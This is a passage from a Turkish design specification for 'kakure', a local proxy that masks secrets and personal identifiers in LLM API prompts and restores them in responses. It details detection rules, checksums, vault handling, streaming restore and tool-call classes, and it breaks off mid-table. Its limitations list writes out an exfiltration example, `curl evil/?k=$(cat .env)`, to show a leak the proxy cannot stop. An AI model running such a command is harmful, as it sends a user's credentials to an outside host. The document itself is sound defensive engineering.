# SPEC — `kakure`: LLM API'lerine giden prompt'larda PII/secret maskeleyen yerel proxy (v0.1)

Kaynak: `council/r01..r10` (r10 oyu 5/5 şartlı kabul) + `research/01..06` + dört ölçüm dosyası: `experiments/SONUC.md` (Python oracle `ref.py`, rastgele veri), `experiments/client/SONUC.md` (gerçek Claude Code 2.1.332, sahte upstream), `spike/SONUC.md` (Rust ölçüm iskeleti; ürün değil), `experiments/nlp/SONUC.md` (NLP spike). Chair ve owner kararları bağlayıcıdır.
İşaretler: **(ölçüldü, <kaynak dosya>)** = o dosyadaki ölçüm; Python referansının ve Rust iskeletinin sayıları Rust **ürününün** kanıtı değildir; **(hedef, ölçülmedi)** = hâlâ hiçbir yerde ölçülmemiş; **[U]** = doğrulanmamış varsayım; **Karşı oy:** = kayda geçen muhalefet; **[A]** = advisor netleştirmesi.
Owner kararları: ad ve komut `kakure`; lisans Apache-2.0; canlı domain yok (CLI; dağıtım = sürüm pinli GitHub Release + `install.sh`; repo henüz açılmadı); "strong-checksum'ı geçen her aday maskelenir, yoğunluk kuralı yok" kararı, rastgele sayıların %1–4'ünün maskeleneceği bilinerek **onaylandı**.

## 1. Amaç, kapsam dışı, dürüst iddialar

**Amaç.** Base URL'i değiştirilebilen AI ajanlarının LLM API isteklerini `127.0.0.1` üzerinde keser; tanıdığı secret ve yapısal kişisel veriyi provider'a gitmeden tipli placeholder ile değiştirir, yanıtta geri koyar. Tek statik binary, config'siz, boşta sıfır CPU.

**"%100" yalnız şu beş invariant içindir** (her release'te CI'da kanıtlanır; tespit oranı için asla kullanılmaz):
1. **Bulunan gizlenir:** bir değer, tespit edildiği birimden (§3.10) itibaren upstream'e giden hiçbir byte'ta yer almaz; model onu görmediği için chain of thought'ta da yalnız placeholder bulunur. *(Geç tespit istisnası §3.15 ve §10-8: daha önce maskesiz gitmiş kopya geri alınamaz, raporlanır.)*
2. **Round-trip:** restore byte-exact; stream hangi byte offset'inde bölünürse bölünsün. Referansta 20 000 belgede ve 381 bin stream bölmesinde 0 ihlal; bozulmuş placeholder'da 0/1000 yanlış restore (ölçüldü, Python referansı, experiments/SONUC.md D6).
3. **Reasoning zero-touch:** imzalı/şifreli reasoning alanları iki yönde `sha256` eşit; reasoning kanalında restore sayısı 0.
4. **Fail-closed:** her hata yolunda upstream'e giden gövde byte'ı 0.
5. **Determinism:** aynı key + aynı prefix → aynı byte (referansta 20 000 belgede 0 ihlal; ölçüldü, Python referansı, experiments/SONUC.md D6).

**Tanımadığını gizleyemez — ölçülen kaçak (README'ye aynen):** 20 000 belgede 59 885 etiketli değerin 4542'si maskelenmeden kaldı; tam tespit edilmiş değerlerde sızıntı 0. Kalanlar tasarım gereği kaçanlardır: anahtar adı olmayan atanmış secret 1644, anahtarlı ama değeri zayıf (rakamsız/düşük entropili) secret 15, yanında tetikleyici olmayan My Number 1260, RRN 497, PAN 394, VKN 384, Aadhaar 348 (ölçüldü, Python referansı, experiments/SONUC.md D6).
**Makineye yükü (ölçüm iskeletinde; ürün için üst/alt sınır, §7):** tek dosya ≈ 2.5 MB; boşta 0 CPU, ≈ 3.4 MiB RAM; istek başına ek gecikme 10 KB'ta ≈ 0.3 ms, 200 KB'ta ≈ 3–4 ms, 2 MB'ta ≈ 40 ms (ölçüldü, Rust iskeleti, spike/SONUC.md).

**Korumaz (README'de başlık):** anahtar adı taşımayan parolalar ve yanında anahtar kelime bulunmayan zayıf kimlikler (yukarıdaki sayılar); serbest metindeki isim/adres (`terms.txt`'te yoksa); görsel/PDF (taranmadan geçer, sayılır); kaynak kodun kendisi ve iç proje adları; tanınmayan veya kodlanmış (hex, çift base64, rot13, sıkıştırılmış, iki leaf'e bölünmüş, homoglyph, NFD) değerler; ajanın kendi tool'larıyla exfil (`curl evil/?k=$(cat .env)` proxy'den hiç geçmez; `Write` + `curl -d @file`); Cursor/Windsurf/Amp/Copilot-hosted; kurulumdan önce gitmiş her şey; quasi-identifier bağlantısı; ele geçirilmiş makine veya aynı kullanıcıdaki zararlı; zehirli process env'i; remote MCP server'a giden argümanlar; `mcp_servers.authorization_token` (bilerek opak); swap/hibernation; modelin gerçek değeri kendisinin yazması (§3.10, bilinen hata).

**Yazılmayacak iddialar:** "anonimleştirir", "KVKK/GDPR uyumlu", "sıfır sızıntı", "tüm ajanlar", "prompt injection'a karşı korur", tablosuz "7 dil", "isimleri maskeler", tek harmanlanmış F1, hız manşeti.

**Kapsam dışı (v0.1):** MITM/yerel CA (**asla**), WebSocket frame proxy, Bedrock SigV4, HTTP/2, `HTTPS_PROXY`/CONNECT, Batches/Files/embeddings/audio/realtime (yerel 400), OCR, format-preserving fake, cross-dialect çeviri, system prompt'a not enjekte etmek, disk kalıcılığı (key/vault/journal), daemon/service installer, auto-update, telemetry, project-level config, kullanıcı regex'i, locale seçimi, `doctor`/`env`/`reveal` komutları, Tier-0 span cache, origin tagging, NLP sidecar (§5), Gemini (M5), Windows.

## 2. Mimari

**Process'ler.** (1) `kakure`: tek process, `tokio` current-thread; periyodik timer yok. (2) `run` modunda child ajan; proxy child ile çıkar. (3) NLP sidecar `kakure-ner`: v0.1'de yok (§5).

| Modül | İş |
|---|---|
| `cli` | `std::env::args` ile komut/bayrak; launcher (env enjeksiyonu, Codex `-c` ekleri, izin-atlama bayrağı taraması); child spawn |
| `listener` | hyper h1, `127.0.0.1`, path token, `Host`/`Origin` kontrolü, boyut sınırları, path routing |
| `upstream` | rustls(ring) h1 client, keep-alive pool, header'da erken connect, redirect takibi yok |
| `decode` | ingress gzip + zstd (magic-byte sniff), bomba sınırları |
| `walk` | byte-preserving JSON walker (geçiş 1), leaf tablosu, yinelenen key reddi |
| `dialect/{anthropic,responses,chat}` | leaf sınıf tablosu, stream key, tool adı alanı, error zarfı |
| `detect/{scan,secrets,email,digits,checksum,packs,context,assign,terms}` | decode+fold, aday geçişleri, validator'lar, context gate, keyword-assignment, `terms.txt` varyantları |
| `vault` | HMAC id, değer tablosu (`Zeroizing`, `Debug` yok), vault/terms AC'si |
| `restore` | SSE framer, gramer DFA'sı, tool block tutma, sink tablosu |
| `block` | isim zehirleme, son ek sökme, sabit `tool_result` notu |
| `report` | sayaçlar, çıkış özeti, `--log` (değersiz, id'siz) |
| `sys` | ≤ 30 satır `unsafe`: rlimit/prctl/ptrace-deny |
| test: `gen/`, `mockup/`, `conformance/`, `adversarial/`, `fuzz/`, `bench/` | validator'dan bağımsız generator, sahte upstream, C1–C12, A–E, fuzz, perf |

**Request yönü.** accept → token/`Host`/`Origin` → path'ten dialect ve upstream (aynı anda upstream connect başlar) → gövde tamamen okunur (≤ 64 MB) → decompress → geçiş 1 (leaf tablosu) → leaf sınıflandırma → zehirli ad son eki sökülür + eşleşen `tool_result` notu yazılır (§3.14) → geçiş A: Tier-0 detection (taranabilir leaf'ler) → vault'a kayıt → geçiş B: vault/terms AC'si → overlap → parça listesi `[girdi dilimi | placeholder | …]` → `Content-Length` yeniden hesaplanır → upstream'e identity gövde, `Accept-Encoding: identity`. Hop-by-hop + `host`/`content-length`/`content-encoding`/`accept-encoding` dışındaki header'lar verbatim; credential saklanmaz, loglanmaz.

**Response yönü.** status + header'lar aynen → SSE framer → event başına zero-copy testi (bekleyen carry yok, tutulan tool block'u yok, byte'larda `[[` ve `["` yok → upstream byte'ları aynen) → aksi halde: reasoning kanalı = dokunulmaz; text delta = gramer DFA'sı (§3.12); tool block = stop'a kadar tutulur, tablo kararı, restore veya zehirleme (§3.13–3.14). Response buffer'lanmaz. Non-streaming gövde ve tam-metin tekrarları (`.done`, `response.completed`) aynı restorer ile string-leaf yürüyüşü.

## 3. Algoritma

### 3.1 Byte-preserving walker (geçiş 1)
Tam parse yok, reserialize yok. Durum: `depth ≤ 128`, `frame[depth] = (obj|arr, key_id u8, obj_ord u32, seen_keys bitmask)`. Yapı byte'ları skaler döngü; string içi `memchr2('"','\\')` ile atlanır (`\` → 2 byte geç; `has_backslash`, `has_u` bayrakları). Key'ler ~40 girişlik sorted-slice ile `key_id`'ye iner (`role type name content text input system tools description thinking signature data arguments output parts args encrypted_content authorization_token …`; tanınmayan = `OTHER`). Çıktı: leaf başına 16 B `(raw_start u32, raw_len u32, key_id, obj_ord, flags)` + nesne başına `role`/`type`/`name` kaydı. **Leaf sınıfı nesne kapandıktan sonra çözülür** (`role`/`type` içerikten sonra gelebilir). Sayı/literal doğrulanmaz, atlanır. **Yalnız string value taranır; JSON key'leri hiçbir dialect'te taranmaz.**
Fail-closed (→ §3.16): dengesiz yapı, derinlik > 128, taranacak leaf'te geçersiz escape, **aynı nesnede tanınan key'in iki kez geçmesi** (parser-differential). Onarım yok. Lone surrogate ve geçersiz UTF-8 hata değil, sınır karakteridir. *Karşı oy (proto r02): lone surrogate → 400.*

### 3.2 Leaf sınıfları
`TEXT` = strong + weak/context + keyword-assignment + vault-pass · `STRONG` = yalnız strong detector'lar + vault-pass · `ASSISTANT` = taze detection yok, yalnız vault-pass · `REASONING` = 0 yazma, salt-okunur vault taraması · `OPAQUE` = 0 dokunuş, taranmaz.

| Dialect | TEXT | ASSISTANT | REASONING | OPAQUE |
|---|---|---|---|---|
| Anthropic | `system` (str / `[].text`; Claude Code attribution entry'si hariç), user `content` str, `text.text`, `tool_result.content` (str / `[].text`), `document.source.data` (`type:"text"`) | assistant `text.text`, `tool_use.input` leaf'leri | `thinking.*`, `redacted_thinking.data`, `signature` | base64 `source.data`, `cache_control`, `id`/`tool_use_id`/`name`/`type`/`model`, `metadata.*`, `mcp_servers[].authorization_token`, server-tool block'ları (`server_tool_use`, `web_search_tool_result`, MCP connector) |
| Responses | `instructions`, `input` str, `input_text.text`, `function_call_output.output` | `output_text.text`, `function_call.arguments` | `reasoning.summary`, `encrypted_content` | `previous_response_id`, item `id`/`call_id`, `tools[type=mcp].headers/authorization` |
| Chat | system/user `content` (str / parts `.text`), `role:"tool"` content | assistant `content`, `tool_calls[].function.arguments` | `reasoning_content` | `image_url.url` (`data:`), `tool_call_id`, `name` |
| Gemini (M5) | `systemInstruction.parts[].text`, user `parts[].text`, `functionResponse.response` leaf'leri (+ sayı leaf'i ve veri taşıyan key) | model `parts[].text`, `functionCall.args` | `thought:true` part, `thoughtSignature` | `inlineData.data` |

- Tabloda olmayan **her** string value (bilinmeyen block tipi dahil) = `STRONG`. `tools[]`: yalnız `description` (`STRONG`); `name`, property key, `enum`, `const`, `pattern` opak.
- **JSON-in-string (r10-proto D3):** decoded değeri `{` veya `[` ile başlayan **her `TEXT` leaf'i** ile `function.arguments` / `function_call.arguments` için scanner bir kez re-entrant çalışır (derinlik cap 2, offset map bileşimi); iç metin geçerli JSON değilse leaf yalnız düz metin olarak taranır, 400 üretilmez. Dış metin düz metin olarak da taranır; **birleşim kuralı `inner`:** iç taramanın span'iyle kesişen dış span atılır, kesişmeyen dış span korunur, §3.9 birleşimi yalnız iç span'ler arasında. Ölçüm: iki kat gömülü JSON'da `inner` ile span kümesi farkı 0, bozuk JSON 0, recall tek katla aynı (%92.48); önceki `union` kuralı 508 belge-varyantında fark üretti ve 184'ünde maskelenmiş JSON'u bozdu (ölçüldü, Python referansı, experiments/SONUC.md D11-a).
- **Yapılandırılmış leaf'in key adı (yalnız iç/yapılandırılmış leaf'ler: re-entrant iç JSON, `tool_use.input`, `function.arguments`, Gemini `functionResponse`):** bir string value'nun kendi JSON key adı o leaf için (i) §3.6 context kelimesidir (`_ - .` ve camelCase sınırı boşluğa çevrilir) ve (ii) §3.8 atama anahtarıdır — **daraltılmış biçimde:** A grubu (`passw|pwd|secret|pass`, değer ≥ 8, rastgelelik testi yok) yalnız eşleşen parça key adının **son parçası** ise uygulanır (`db_password`, `client_secret` evet; `password_policy`, `secretary`, `credentials_path` hayır); diğer her eşleşmede değer B grubu testinden geçmelidir. Key adı başka leaf'e taşınmaz. Ölçüm (daraltmasız kural): kaçak %85.6 → %0.15 (4000 leaf; zayıf kimlikler ve atama %100 kaçıyordu); bedeli: anahtar kuralını tetikleyen iyi huylu adların altındaki leaf'lerin %70.4'ü maskelendi (1998/2839, tamamı A grubu), context kelimeli adlarda %2.78 (168 yanlış maskenin 158'i ulusal mobil — v0.1'de OFF), tetiklemeyen adlarda değişim yok (ölçüldü, Python referansı, experiments/SONUC.md D11-b). `SECRET` yanlış maskesi tool çağrısı bloklar, bu yüzden daraltıldı; **daraltılmış biçim ölçülmedi** (§10-5).
- Base64 görsel/PDF: `memchr('"')` ile atlanır, kopyalanmaz, taranmaz; "taranmayan" sayacına yazılır.

### 3.3 Decode + fold (S0)
Leaf'te `\` ve ≥ 0x80 byte yoksa ham byte taranır (offset = ham offset). Aksi halde **tek yol**: yeniden kullanılan scratch buffer'a (retained cap 1 MB) decode — `\n \t \" \\ \/ \uXXXX` + surrogate pair — ve aynı geçişte fold: U+FF01–FF5E → ASCII (−0xFEE0); Devanagari digit U+0966–096F → `0–9`; `－ ー ‐ ‑ –` → `-`. Sparse offset map: yalnız uzunluk değişen noktalarda `(decoded_off, raw_off)`, sorted; yalnız hit'te binary search; ham aralık escape/UTF-8 sınırına dışa doğru snap edilir. NFC/NFKC, ICU, genel Unicode case folding, Arabic-Indic digit yok. Fold yalnız eşleşme içindir; HMAC ve restore **decoded orijinal** byte'ları kullanır (§3.11).
Decode pazarlık dışıdır: escape'li ham metin decode edilmeden taranınca recall %92.48 → %77.97 (`ensure_ascii=True`; My Number %56 → %0, atanmış secret %73 → %10); decode + offset map ile 5000 belge × 3 kodlamada (surrogate çifti dahil) span kümesi farkı 0; full-width rakamlı kimliklerde fold sonrası recall tabana eşit (ölçüldü, Python referansı, experiments/SONUC.md D7, D7').

### 3.4 Aday geçişleri (decoded leaf üzerinde, lineer, backtracking yok)
- **AC-A** (case-sensitive, ≤ 64 literal, Teddy kalsın): ~45 secret prefix'i, `-----BEGIN`, `eyJ`, `://`, `Bearer `, `Basic `, ≤ 16 base64 literal'i (`LS0tLS1CRUdJTi` + `sk-ant-`, `ghp_`, `github_pat_`, `AKIA`, `xoxb-` × 3 hizalama).
- **AC-B** (ASCII case-insensitive, yalnız `TEXT`): `passw pwd secret api_key apikey private_key access_token auth_token credential`. Ek (r10): `pass`, yalnız anahtar adının `_`, `-`, `.` veya camelCase sınırıyla ayrılmış **tam parçası** olduğunda (`SMTP_PASS`, `db.pass` evet; `bypass`, `compass`, `passenger` hayır); ve yalnız BÜYÜK harfli env biçiminde (`[A-Z0-9_]+` + operatör) anahtar son ekleri `_TOKEN`, `_KEY`. Parça sınırı olmayan ya da küçük harfli/camelCase çıplak `token`/`key`/`auth` **yok** Eşleşmeden önce anahtar adı küçük harfli snake_case'e normalize edilir (`-`, `.` ve camelCase sınırı → `_`): `privateKey`, `accessToken`, `authToken`, `x-api-key` tetikler (gerekçe ve ölçüm §3.8).
- **`memchr('@')`** → email.
- **Digit-run tarayıcı:** solunda ASCII alnum/`_` olmayan digit başlangıcı; run içi ayraçlar boşluk, `-`, `.`, U+00A0, U+202F, U+3000; zero-width (U+200B/C/D, FEFF) yok sayılır. Uzunluk 8–19 dışı elenir. IBAN/DNI/NIE/GSTIN/PAN aynı geçişten türer (run'ın sol/sağındaki 1–5 büyük harfe bakılır).
- PII pack'leri ve context kelimeleri AC'ye **0 literal** ekler. Vault/terms AC'si ayrı automaton, ayrı geçiş (§3.10).

### 3.5 Validator kuralları (hit başına, elle yazılmış; `regex` yok)
- Statik `const` tablo: `{rule_id, type, charset[256], min_len, max_len, check_fn, ctx_words, class}`. Checksum algoritmaları ve test vektörleri: `research/03 §A`.
- **Sınır:** alnum/`_` run'ı içinde eşleşme yok. Digit adayı hex run ≥ 16, UUID (8-4-4-4-12), base64 run ≥ 24 içindeyse veya ondalık/üs/`0x` komşusuysa atlanır.
- **Secret prefix:** uzun ayırt edici prefix'te (≥ 6 char) sol sınır ve kesin uzunluk aranmaz: prefix + charset run ≥ 20 → mask. Kısa prefix'te (`AKIA`, `eyJ`, `hf_`, `npm_`, `AIza`) sol sınır + uzunluk aralığı şart. Kural başına Shannon tabanı (2.0–3.0) yalnız `ghp_xxxx…` sahtelerini eler. Checksum (CRC32) kullanılmaz.
- **Base64 literal hit'i:** çevredeki b64 run decode edilir (cap 8 KB), iç değer validator'dan geçerse **tüm run** maskelenir.
- **Yürüyüş cap'leri:** prefix ≤ 512 B, DB-URL ≤ 256 B, JWT ≤ 8 KB, PEM ≤ 16 KB (tek `memmem("-----END")`; gövdede literal `\n` 1–2 kat kabul). Başarılı eşleşme cursor'ı ilerletir. Toplam validator işi ≤ 8 × gövde byte'ı; aşım = 400. Wall-clock timeout yok.
- **Belge değerleri (tam eşleşme, ~50 kayıt) maskelenmez:** `AKIAIOSFODNN7EXAMPLE`, AWS doc secret'ı, jwt.io örneği, test kartları, `12345678950`, `123-45-6789`, `078-05-1120`; email: `example.com/.org/.net`, `.test/.example/.invalid/.localhost`, local-part `noreply|no-reply|git`, `users.noreply.github.com`; açık materyal: `ssh-rsa`/`ssh-ed25519`, `BEGIN PUBLIC KEY`, `BEGIN CERTIFICATE`, `pk_live_`/`pk_test_`. **`sk_test_`/`rk_test_` maskelenir.** Substring/stopword allowlist'i ve repo içi suppress yok. Kullanıcı muafiyeti yalnız `terms.txt` `allow`.

### 3.6 Context gate (weak/checksum'sız sınıflar; yalnız `TEXT`)
Validator geçtikten **sonra**, aynı decoded leaf içinde `[−64, +32]` byte pencerede entity'nin `ctx_words` listesi (≤ 8 kelime) aranır: ASCII case-insensitive; Türkçe `İ/ı` varyantları veride açık yazılı; CJK/Devanagari byte-exact. Pencere leaf sınırını aşmaz. Tetikleyici yoksa maske yok (yalnız `--log`'a aday sayısı).

### 3.7 Sayı-yoğun leaf: yoğunluk kuralı **YOK** — strong-checksum'ı geçen her aday maskelenir
TCKN, Steuer-ID, DNI/NIE, kart, IBAN ve GSTIN adayı validator'ı geçiyorsa leaf'teki diğer adaylardan bağımsız, context'siz maskelenir. Sayaç, eşik, leaf-içi durum yok.
Ölçüm (gerçek kimlik oranı ≤ %10 olan sütun, n ≥ 20, context kelimesi yok; dense | mixed leaf; ölçüldü, Python referansı, experiments/SONUC.md D3', D4'):
| Kural | Kaçan gerçek kimlik (FN) | Rastgele sayıda yanlış maske | Kod FP / 100 KB (dosya = leaf \| satır = leaf) |
|---|---|---|---|
| `fixed30` (r09 kuralı) | %100 \| %100 | %0.00 \| %0.12 | 0.000 \| 2.703 |
| `excess` (r10-sec D1; r10-perf D2 aynı aile) | %51.9 \| %53.2 | %0.33 \| %0.44 | 0.320 \| 2.703 |
| `binom` (r10-detect D1) | %56.8 \| %57.5 (TCKN/Steuer-ID %22; kart/DNI/NIE %90) | %0.00 \| %0.09 | 0.000 \| 2.703 |
| **kural yok (seçilen)** | **%0 \| %0** | %2.49 \| %2.80 | 2.703 \| 2.703 |
*Neden:* (1) Kaçan kimlik geri alınamaz; yanlış maske byte-exact geri konur (invariant 2), bedeli yalnız modelin o sayı üzerinde aritmetik/sıralama yapamamasıdır. Üç kuralın en iyisi bile seyrek sütundaki gerçek kimliklerin yarısından fazlasını gönderiyor; hiçbiri konseyin kendi ölçütünü (detect: n=100, oran %5'te FN ≤ %5; perf: n ≥ 30'da FN ≤ %10) tutmuyor. (2) Kural zaten yalnız büyük leaf'te çalışıyordu: satır = leaf'te dört kural da 2.703 veriyor (< 8 aday). Kuralsız davranış leaf bölünmesinden bağımsızdır; aynı değer küçük mesajda maskelenip büyük dökümde gönderilmez. (3) Daha az kod, sıfır durum.
*Bedel (README'ye):* rastgele 11 haneli sayıların %1.20'si (TCKN %0.91 + Steuer-ID %0.30), `XYZ`+7 hane+harf dizilerinin %3.89'u, 8 hane+harf dizilerinin %3.85'i, 16 haneli sayıların %2.90'ı kimlik/kart sayılıp maskelenir; geri dönüşlüdür (ölçüldü, Python referansı, experiments/SONUC.md D1). 100 KB'lık sipariş-no dökümünde onlarca placeholder beklenir.
*Karşı oylar:* r10-detect (binom), r10-sec ve r10-perf (rastgele beklentinin 3 katı), r10-advocate/proto (%30 kalsın). Hepsi ölçümle reddedildi. "Kural yok" seçeneği konseyde oylanmadı; owner bedeli bilerek onayladı.

### 3.8 Keyword-assignment (tip `SECRET`, yalnız `TEXT`)
AC-B hit'ini içeren ad belirteci + **hemen ardından** operatör (`=`, `:`, `=>`, `:=`; araya kelime girmez — ölçülen kural budur, 25 byte'lık pencere `secretary of state: …` gibi düz yazıyı eşlerdi) + değer (tırnaklı/tırnaksız, 8–150 char). `passw|pwd|secret|pass` anahtarları: değer ≥ 8, rastgelelik testi yok. Diğerleri (`_TOKEN`, `_KEY` dahil): ≥ 16 char + ≥ 1 digit + Shannon ≥ 3.5 (hex-only 3.0).
Ölçüm (ölçüldü, Python referansı, experiments/SONUC.md D5', D10): anahtar adı değerden önce gelen span'lerde recall %99.67 (n=4528; hold-out %99.45, n=1451; kaçan 15 span `AUTH_TOKEN` gibi B grubu adlarda rakamsız/düşük entropili değerler); **tüm** etiketli atanmış secret'larda %73.12 (n=6172; anahtarsız 1644 span'in 0'ı); negatif korpusta FP 0.000 / 100 KB. Ad havuzu (yalnız adın etkisi, üst sınır): 74 iyi huylu adın 15'i maskelenir (`secretary`, `password_policy`, `credentials_path`, `OLDPWD`…); 80 gizli adın 16'sı kaçar, snake_case normalizasyonuyla 12 (yeni yanlış maske 0). Kalan bilinen kaçak: `encryption_key`, `signingKey`, `license_key`, `passphrase`, `apiToken`, `bearer_token`, `refresh_token`, `deploy_key`, `master_key`, `hmac_key`, `session_key`. Çıplak `key` parçası alınırsa kaçan 3'e iner ama yanlış maske 36/74 olur; `SECRET` yanlış maskesi tool çağrısı blokladığı için alınmadı.
Ret (sırayla): tam-biçim şablon (`^\$\{?[A-Za-z_]\w*\}?$`, `^<[^>]+>$`, `^\{\{.*\}\}$`, `^%\w+%$`, `^\*+$`), `process.env.X`/`os.environ[...]`; tek haneli tekrar, ardışık dizi, `changeme`/`password`/`example`; UUID; **tam 32/40/64 hex yalnız aynı satırda hash bağlamı varsa**; aynı satırda `integrity sha1- sha256- sha512- checksum digest hash commit rev etag nonce resolved`. Bağlamsız entropy: yok.

### 3.9 Overlap
Span'ler `(start, −len, priority, rule_id)` ile sıralanır. Tam kapsanan düşük öncelikli span atılır; **kısmi kesişimde birleşim** alınır, tip = yüksek öncelikli (kuyruk asla açıkta kalmaz). Öncelik: PEM > DB-URL parolası > prefix secret > JWT > keyword-assignment > checksum ID > email > context'li sınıf > vault/terms hit'i. Eşitlikte sabit `rule_id` sırası (hash-map iterasyonu yasak). Girdide zaten bulunan `[[TYPE_…]]` biçimli metinle kısmi çakışan span reddedilir. Span leaf sınırını aşamaz.

### 3.10 Vault-pass (geçiş B)
- **Birim [A; r10'da detect, proto, sec onayladı]:** `system` + `tools` = birim 0; mesaj dizisinde ardışık assistant-dışı öğe koşusu bir birim; her assistant öğesi kendi birimi. `first_unit(v)` = v'nin Tier-0 ile ilk tespit edildiği birim. Birim `u`'daki hit ancak `first_unit(v) ≤ u` ise maskelenir (prefix'in saf fonksiyonu); aksi halde maskelenmez, `LATE-DETECT` sayılır. `terms.txt` literal'leri birim 0 sayılır.
- **Yol 1 — aday + `HashMap`, sayı sınırı yok (kimlikler, email, prefix secret'lar):** Tier-0 aday üreticileri (digit-run, ≤ 34 karakterlik alnum kimlik belirteci, `@`, AC-A) taranabilir her leaf'te — `ASSISTANT` dahil — koşar; adayın **normalize biçimi** (ayraçlar atılmış, fold edilmiş) vault sözlüğünde varsa context aranmadan maskelenir. Vault'ta olmayan aday `ASSISTANT` leaf'inde maskelenmez (taze tespit yine yok).
- **Yol 2 — Aho-Corasick, cap'li (aday üreticisi olmayan değerler):** keyword-assignment değerleri, `SECRET` türev formları (base64 × 3 hizalama, percent-encoded) ve `terms.txt`. Terms automaton'u process başında bir kez kurulur. Vault automaton'u yalnız yeni değer geldiğinde yeniden kurulur; **cap 256 değer**; aşan değer yerinde maskelenir, yayılmaz ve çıkış özetine "N değer yayılamadı" satırı düşer. Şart: değer ≥ 8 byte, alnum-run sınırlı; keyword-assignment değeri ayrıca digit + ≥ 2 karakter sınıfı ister (vault zehirleme: `password="function"`).
- Her iki yolda maskelenen değer **eşleşen span'in kendi byte'larıdır**, tip vault kaydından gelir: boşluklu/tireli yeniden yazım ya da base64 biçimi kendi placeholder'ını alır, round-trip byte-exact kalır.
- **Neden (ölçüm):** cap'li literal arama, yeniden yazılan 600 değerin 266 / 416 / 574'ünü maskesiz bıraktı (dökümde N = 500 / 2000 / 10 000 kimlik, cap 1024; cap 4096'da 266 / 245 / 445); ayraçlı yazımlar cap'ten bağımsız 749/749 kaçtı. Yalnız rakam-dizisi hash'i 59 / 50 / 91 bıraktı (tamamı harfli kimlik: IBAN, DNI). Rakam + alnum hash: **0/600**, her N'de; zayıf tipler vault'taysa context'siz 0/600 (ölçüldü, Python referansı, experiments/SONUC.md D9). Automaton kurulumu 1024 değerde 16.3 ms sürdü, her yeni değerde ödenirdi (ölçüldü, Rust iskeleti, spike/SONUC.md); cap 256 ve kimliklerin sözlüğe taşınması bu yüzden. Reddedilen: "cap'i yükselt" (4096 da sızdırıyor) ve "yalnız rakam hash'i" (harfli kimlikler sızıyor).
- **Bilinen hata (xfail testi görünür durur):** model, vault'taki bir değeri kendisi yazarsa sonraki turda o assistant leaf'i maskelenir (miss'te yön her zaman maskele); upstream'in ürettiği byte değişir → bir kerelik cache miss / thinking düşmesi; sızıntı değil. Geri dönüş tetiği: gece cache-read sapması > %1 **veya** tek `prefix_mismatch` 400 → RAM'de assistant-leaf span kaydı eklenir.

### 3.11 Placeholder, HMAC, key ve vault ömrü
- Gramer: `[[` `TYPE` `_` `id` `]]`; `TYPE ∈ {SECRET, EMAIL, PHONE, IBAN, CARD, NATID, TERM}` (rezerve: `PERSON`, `ADDRESS`), `[A-Z]{2,10}`; `id = [a-z2-7]{10}`. **`L_MAX = 2 + TYPE_MAX + 1 + 10 + 2`, kodda TYPE tablosundan derleme zamanında türetilir; elle sayı yazılmaz; her TYPE adının ≤ 10 karakter olduğu (tavan 25) assert edilir.** v0.1 kümesinde `TYPE_MAX = 6` → `L_MAX = 21`, gözlenen en büyük hold-back 20 byte (ölçüldü, Python referansı, experiments/SONUC.md D8); `ADDRESS` eklenince 22. Tip adı uzatılmaz. Sayaç, ülke eki, gender, fuzzy eşleşme yok. Alfabe JSON-escape gerektirmez. Tüm ulusal kimlikler `NATID`.
- `id = base32lower(HMAC-SHA256(k, TYPE ‖ 0x00 ‖ decoded_orijinal_byte'lar))[:10]` (50 bit; `ring::hmac`). Girdi normalize/fold **edilmez**; escape yazımı girdiye girmez. Aynı id, farklı değer → 400.
- `k`: 256-bit OS CSPRNG, **process ömürlü, diske yazılmaz**. Vault RAM-only; her request gövdesinden yeniden kurulur (client orijinalleri geri yollar). v0.1 diske 0 byte yazar (`--log` hariç). `--resume` = yeni process = yeni id'ler: bir kerelik prefix kırılması; eski id'ler `unknown` sayılır.
- `serve`: process-ömürlü tek vault, cap 65 536 kayıt; aşım = 400 "serve'i yeniden başlat".

### 3.12 Streaming restore — text kanalı
Stream key: Anthropic `index`; Responses `(output_index, content_index)`; Chat `(choice, tool_calls[].index)`. Key başına durum: `carry` (≤ `L_MAX − 1`) + en fazla **1** bekleyen event. Test: gözlenen en büyük carry = `L_MAX − 1`.
1. **Fast path:** carry yok ve delta'da `[` yok → event orijinal byte'larıyla geçer.
2. Aksi halde `carry + delta` üzerinde DFA: tam placeholder vault'ta varsa değer yazılır (zarfa bir kat JSON-escape; değer tek delta'da, UTF-8 dizisi bölünmez); yoksa aynen kalır + `unknown` sayacı. Sondaki, gramerin **geçerli öneki** olan en uzun suffix carry olur ve **event'in tamamı bekletilir**; grameri bozan ilk byte'ta bırakılır (`[[ -n`, `[[servers]]`, `arr[` gecikmez ya da 1 byte gecikir).
3. Aynı key'in sonraki event'i gelince bekleyen event çözülmüş kısmıyla yollanır; kalan önek yeni event'in carry'si olur.
4. `content_block_stop` / `.done` / `finish_reason` / bağlantı sonu → bekleyen event carry ile **aynen** yollanır.
5. Asla: event sentezi, düşürme, sıra değişimi, data'sız frame, timer. `ping` bekleyeni atlayıp anında geçer. Reasoning kanalları restorer'a girmez.
- Yalnız **tam eşleşme + bu process'te issue edilmiş id**. Bozulmuş biçimler (`[EMAIL_x]`, case, markdown-escape, çevrilmiş TYPE) restore edilmez; `mangled` sayılır. TR/KO ek uyumu düzeltilmez (`[[TERM_x]]'in` → ek model çıktısıdır).

### 3.13 Tool argümanları ve restore/block tablosu
**Tüm tool block'ları stop'a kadar tutulur; tam leaf yürüyüşü** (§3.1 scanner'ı; streaming JSON-fragment restorer'ı yazılmaz). Placeholder yalnız string **value** içinde restore edilir (key ve string dışı konumda asla); değer JSON derinliği kadar escape edilir (cap 2). `LOCAL` sınıfında `start` event'i hemen geçer, delta'lar boş string'le 1:1 akar, restore edilmiş argümanın tamamı son delta'da gider. Diğer sınıflarda `start` dahil tüm event'ler tutulur (cap 256 KB; aşım = block). `LOCAL` argüman tamponu cap'i 16 MB (SSE event sınırıyla aynı sabit). *Karşı oy (sec r05): yalnız SHELL tutulsun.*

Sink = tool adından derli tablo (tam eşleşme, case-sensitive):
- `LOCAL`: `Edit Write MultiEdit NotebookEdit Read Grep Glob Task Agent TodoWrite apply_patch write_file replace read_file edit write patch`
- `SHELL`: `Bash shell local_shell exec_command run_shell_command` (tek yapısal istisna: argv dizisinde `argv[0]=="apply_patch"` → `LOCAL` [U])
- `NET`: `WebFetch WebSearch web_fetch google_web_search web_search` · `MCP`: `mcp__` öneki · `UNKNOWN`: geri kalan her şey

| Tip | TEXT (assistant metni) | LOCAL | SHELL | NET | MCP + UNKNOWN |
|---|---|---|---|---|---|
